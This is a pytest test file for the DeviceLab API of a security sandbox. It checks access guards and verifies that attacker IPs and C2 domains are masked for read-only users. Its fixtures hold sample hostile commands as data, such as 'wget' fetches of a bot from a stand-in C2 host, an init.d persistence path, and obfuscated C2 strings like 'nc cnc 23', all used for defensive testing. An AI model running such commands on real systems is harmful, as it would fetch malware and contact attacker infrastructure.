# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.

"""API locale de DeviceLab (ref #4637) : gardes, lecture masquée, zip admin, demande de passage par geste."""
import importlib.util
import json
import sys
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
sys.path.insert(0, str(PKG.parent / "secubox-sas-banc"))
sys.path.insert(0, str(PKG.parents[1] / "common"))
from secubox_core.auth import require_jwt, require_lecture  # noqa: E402

_spec = importlib.util.spec_from_file_location("devicelab_api", PKG / "api" / "main.py")
main = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(main)
ID = "20261210000000-deadbeef"
GESTE = {"X-SBX-Geste": "1"}


def test_gardes_explicites():
    gardes = {r.path: [d.call for d in r.dependant.dependencies] for r in main.app.routes if hasattr(r, "dependant")}
    assert set(gardes) == {"/health", "/modeles", "/passages", "/passages/{ident}", "/passages/{ident}.zip", "/passer",
                           "/passages/{ident}/complet", "/c2", "/c2/vivant", "/c2/scenarios", "/c2/capture",
                           "/c2/rejeu", "/c2/couper", "/c2/emuler", "/c2/scenarios/{modele}/{empreinte}", "/detoner"}
    for p in ("/modeles", "/passages", "/passages/{ident}"):
        assert require_lecture in gardes[p] and require_jwt not in gardes[p]
    assert require_jwt in gardes["/passages/{ident}/complet"]
    assert require_jwt in gardes["/passages/{ident}.zip"] and require_jwt in gardes["/passer"]


def test_sans_jeton_refuse():
    c = TestClient(main.app)
    assert c.get("/health").json() == {"status": "ok"}
    assert c.post("/passer", headers=GESTE, json={"modele": "camera-arm-openipc", "session": "s1"}).status_code == 401
    assert c.get(f"/passages/{ID}.zip").status_code == 401


@pytest.fixture
def env(tmp_path, monkeypatch):
    passages, run, mods = tmp_path / "passages", tmp_path / "run", tmp_path / "modeles.d"
    passages.mkdir()
    run.mkdir()
    mods.mkdir()
    (mods / "camera-arm-openipc.toml").write_text((PKG / "modeles.d" / "camera-arm-openipc.toml").read_text())
    monkeypatch.setattr(main, "PASSAGES", passages)
    monkeypatch.setattr(main, "RUN", run)
    monkeypatch.setattr(main, "MODELES", mods)
    yield tmp_path
    main.app.dependency_overrides.clear()


@pytest.fixture
def client_admin(env):
    main.app.dependency_overrides[require_jwt] = lambda: {"sub": "admin"}
    main.app.dependency_overrides[require_lecture] = lambda: {"sub": "admin"}
    return TestClient(main.app)


@pytest.fixture
def client_lecture(env):
    def refus():
        from fastapi import HTTPException
        raise HTTPException(401, "jeton requis")
    main.app.dependency_overrides[require_jwt] = refus
    main.app.dependency_overrides[require_lecture] = lambda: {"sub": "lecteur"}
    return TestClient(main.app)


@pytest.fixture
def passage_avec_ip(env):
    d = env / "passages" / ID
    d.mkdir()
    # rapport non figé exprès (ancien ou altéré) : l'API masque quand même à la lecture
    (d / "rapport.json").write_text(json.dumps({
        "format": "secubox-devicelab/rapport/1", "id": ID, "modele": "camera-arm-openipc", "arch": "arm",
        "debut": "2026-12-10T00:00:00Z", "fin": "2026-12-10T00:05:00Z", "erreur": None, "clone_detruit": True,
        "niveaux": [{"niveau": "L2", "technique": "T1105", "phase": "telechargement",
                     "preuve": "wget http://192.168.1.1/bot"}],
        "compteurs": {"L4": 0, "L3": 0, "L2": 1, "L1": 0, "L0": 0}, "octets_sortis": None,
        "scenario": {"etapes": [{"n": 1, "commande": "wget http://192.168.1.1/bot", "sortie": "connect 192.168.1.1:80",
                                 "flux": [{"dest": "192.168.1.1", "port": 80}]}]},
        "persistance": [{"chemin": "/etc/init.d/S99bot", "survit": True, "persistance_prouvee": True}],
        "persistance_statut": "evaluee",
        "niveaux_extra": "wget http://c2.evil-botnet.ru/x",
        "c2": [{"domaine": "c2.evil-botnet.ru"}], "c2_groupes": [{"signature": "irc"}],
        "extraits": [{"texte": "secret"}], "textes": [{"chemin": "/tmp/x"}], "fichiers": [{"chemin": "/tmp/y"}],
        "contacts_groupes": [{"destinations": ["192.168.1.1", "2001:db8::1:2"]}]}))
    (d / "textes.zip").write_bytes(b"PKzip")
    return ID


def test_passer_exige_le_geste(client_admin):
    assert client_admin.post("/passer", json={"modele": "camera-arm-openipc", "session": "s1"}).status_code == 400


def test_passer_depose_la_demande(client_admin, env):
    r = client_admin.post("/passer", headers=GESTE, json={"modele": "camera-arm-openipc", "session": "s1"})
    assert r.status_code == 200 and r.json() == {"etat": "demande"}
    assert json.loads((env / "run" / "demande-file").read_text()) == {
        "acteur": "admin", "modele": "camera-arm-openipc", "session": "s1"}
    assert (env / "run" / "demande-file").stat().st_mode & 0o777 == 0o640


def test_passer_demande_en_attente_409(client_admin, env):
    corps = {"modele": "camera-arm-openipc", "session": "s1"}
    assert client_admin.post("/passer", headers=GESTE, json=corps).status_code == 200
    r = client_admin.post("/passer", headers=GESTE, json=dict(corps, session="s2"))
    assert r.status_code == 409
    assert json.loads((env / "run" / "demande-file").read_text())["session"] == "s1"
    # seuls la demande et le verrou d'armement (fichier vide, flock) : aucun temporaire laissé
    assert sorted(p.name for p in (env / "run").iterdir()) == ["c2-armement.verrou", "demande-file"]


@pytest.mark.parametrize("corps", [
    {"modele": "../etc", "session": "s1"}, {"modele": "inconnu", "session": "s1"},
    {"modele": "camera-arm-openipc", "session": "../../etc/passwd"}, {"modele": "camera-arm-openipc", "session": ".x"},
    {"modele": "camera-arm-openipc", "session": "a/b"}, {"modele": "camera-arm-openipc"}, {},
])
def test_passer_refuse_un_corps_douteux(client_admin, env, corps):
    assert client_admin.post("/passer", headers=GESTE, json=corps).status_code in (400, 404, 422)
    assert not (env / "run" / "demande-file").exists()


def test_passer_refuse_au_lecteur(client_lecture, env):
    r = client_lecture.post("/passer", headers=GESTE, json={"modele": "camera-arm-openipc", "session": "s1"})
    assert r.status_code == 401 and not (env / "run" / "demande-file").exists()


def test_modeles(client_lecture):
    (m,) = client_lecture.get("/modeles").json()["modeles"]
    assert m == {"nom": "camera-arm-openipc", "emoji": "📷", "type": "camera", "arch": "arm", "services": [23, 80, 554],
                 "versions": ["nightly-20261209"], "memoire_max": "256M", "duree": 300, "priorite": 10}


def test_passages_resume_sans_adresse(client_lecture, passage_avec_ip):
    r = client_lecture.get("/passages")
    (p,) = r.json()["passages"]
    assert p["id"] == ID and p["modele"] == "camera-arm-openipc" and p["compteurs"]["L2"] == 1
    assert "192.168.1.1" not in r.text and "2001:db8" not in r.text


def test_passage_masque_les_adresses(client_lecture, passage_avec_ip):
    r = client_lecture.get(f"/passages/{passage_avec_ip}")
    assert "192.168.1.1" not in r.text and "2001:db8" not in r.text
    j = r.json()
    assert j["niveaux"][0]["niveau"] == "L2" and j["compteurs"]["L2"] == 1
    assert j["persistance"][0]["categorie"] == "init" and "chemin" not in j["persistance"][0] and j["zip"] is True
    assert j["persistance"][0]["persistance_prouvee"] is True and j["persistance_statut"] == "evaluee"


def test_liste_blanche(client_lecture, passage_avec_ip):
    for url in (f"/passages/{passage_avec_ip}", "/passages"):
        r = client_lecture.get(url)
        for interdit in ("c2_groupes", "contacts_groupes", "extraits", "textes", "fichiers", "niveaux_extra",
                         '"c2"', "evil-botnet", "http://", "secret", "/tmp/"):
            assert interdit not in r.text, (url, interdit)
    j = client_lecture.get(f"/passages/{passage_avec_ip}").json()
    assert set(j) == {"id", "modele", "version", "arch", "debut", "fin", "duree", "erreur", "clone_detruit",
                      "octets_sortis", "persistance_statut", "mode", "c2_destination_masquee", "niveaux", "compteurs", "scenario", "persistance", "zip"}
    import hashlib
    cmd = "wget http://192.168.1.1/bot"
    assert j["scenario"]["etapes"][0]["commande"] == {"longueur": len(cmd), "sha256": hashlib.sha256(cmd.encode()).hexdigest()}
    assert j["niveaux"][0]["preuve"] == main.PHRASES["telechargement"]
    assert "flux" not in j["scenario"]["etapes"][0]


FUITES = ("wget evil.icu/x", "ping c2.space", "a.b.c.gq", "c2.example.ml:80", "host xn--80ak6aa92e.xn--p1ai",
          "evil[.]com", "c2\u3002xyz", "nc cnc 23", "curl 0x7f000001", "ping 3232235777", "[::1]:80")


@pytest.mark.parametrize("fuite", FUITES)
def test_aucun_texte_d_attaquant_en_lecture_anonyme(client_lecture, env, fuite):
    """Revue N1 : chaque échantillon qui contournait le masquage par motif, dans chaque champ libre."""
    d = env / "passages" / ID
    d.mkdir()
    (d / "rapport.json").write_text(json.dumps({
        "id": ID, "modele": fuite, "version": fuite, "arch": fuite, "debut": fuite, "fin": fuite, "erreur": fuite,
        "persistance_statut": fuite, "clone_detruit": fuite, "octets_sortis": fuite, "duree": fuite,
        "niveaux": [{"niveau": fuite, "technique": fuite, "phase": fuite, "preuve": fuite},
                    {"niveau": "L1", "technique": "T1105", "phase": "telechargement", "preuve": "commande : " + fuite}],
        "compteurs": {"L1": fuite},
        "scenario": {"etapes": [{"n": fuite, "commande": fuite, "sortie": fuite, "debut": fuite}],
                     "erreur": fuite, "interrompu_a": fuite},
        "persistance": [{"chemin": "/etc/init.d/" + fuite, "sha256": fuite, "taille": fuite, "type": fuite}]},
        ensure_ascii=False))
    for url in (f"/passages/{ID}", "/passages"):
        r = client_lecture.get(url)
        assert r.status_code == 200
        texte = r.content.decode()
        assert fuite not in texte and json.dumps(fuite)[1:-1] not in texte, (url, fuite)
        for morceau in ("evil", "c2.", "xn--", "cnc", "0x7f", "3232235777", "::1", ".gq", ".ml"):
            if morceau in fuite:
                assert morceau not in texte, (url, morceau)
    j = client_lecture.get(f"/passages/{ID}").json()
    assert j["erreur"] == "autre" and j["scenario"]["erreur"] == "autre"


def test_identifiant_valide(client_lecture):
    assert client_lecture.get("/passages/x").status_code == 400
    assert client_lecture.get("/passages/20261210000000-00000000").status_code == 404


def test_zip_exige_jwt(client_lecture):
    assert client_lecture.get("/passages/20261210000000-deadbeef.zip").status_code in (401, 403)


def test_zip_admin(client_admin, passage_avec_ip):
    r = client_admin.get(f"/passages/{passage_avec_ip}.zip")
    assert r.content == b"PKzip" and "infected" in r.headers["x-avertissement"]
    assert client_admin.get("/passages/20261210000000-00000000.zip").status_code == 404


def test_pas_de_route_direct(client_lecture):
    assert client_lecture.get("/passages/20261210000000-deadbeef/direct").status_code == 404


def test_fichiers_systeme():
    svc = (PKG / "systemd" / "secubox-devicelab-api.service").read_text()
    for x in ("User=secubox-devicelab", "ProtectSystem=strict", "ReadWritePaths=/run/secubox -/run/secubox-devicelab",
              "RestrictAddressFamilies=AF_UNIX", "UMask=0027", "ExecStartPre=+/bin/rm -f /run/secubox/devicelab.sock",
              "chmod 660 /run/secubox/devicelab.sock", "-m 0750 /run/secubox-devicelab", "--uds /run/secubox/devicelab.sock",
              "AppArmorProfile=secubox-devicelab-api"):
        assert x in svc
    assert "RuntimeDirectory=secubox" not in svc and "--port" not in svc
    aa = (PKG / "apparmor" / "secubox-devicelab-api").read_text()
    assert "profile secubox-devicelab-api" in aa and "deny /etc/secubox/secrets/** rwklx" in aa
    assert "complain" not in aa and "network inet" not in aa and "audit.log" not in aa
    ng = (PKG / "nginx" / "devicelab.conf").read_text()
    assert "location /api/v1/devicelab/" in ng and "unix:/run/secubox/devicelab.sock:/" in ng
    menu = json.loads((PKG / "menu.d" / "480-devicelab.json").read_text())
    assert menu["id"] == "devicelab" and menu["api"] == "/api/v1/devicelab/"
    espaces = json.loads((PKG.parent / "secubox-hub" / "espaces.json").read_text())
    assert "devicelab" in espaces.get("modules", espaces)


def test_complet_admin_voit_les_domaines(client_admin, passage_avec_ip):
    r = client_admin.get(f"/passages/{passage_avec_ip}/complet")
    assert r.status_code == 200 and "c2.evil-botnet.ru" in r.text and "http://c2.evil-botnet.ru/x" in r.text
    assert "192.168.1.1" in r.text and "2001:db8::1:2" in r.text  # admin : IP de l'attaquant en clair
    assert r.json()["c2"] == [{"domaine": "c2.evil-botnet.ru"}]


def test_complet_refuse_au_lecteur(client_lecture, passage_avec_ip):
    assert client_lecture.get(f"/passages/{passage_avec_ip}/complet").status_code == 401
    for url in (f"/passages/{passage_avec_ip}", "/passages"):
        txt = client_lecture.get(url).text
        assert "evil-botnet" not in txt and "192.168.1.1" not in txt and "2001:db8" not in txt


def test_rapport_sur_disque_intact(client_admin, client_lecture, env, passage_avec_ip):
    avant = (env / "passages" / passage_avec_ip / "rapport.json").read_bytes()
    client_admin.get(f"/passages/{passage_avec_ip}/complet")
    assert (env / "passages" / passage_avec_ip / "rapport.json").read_bytes() == avant
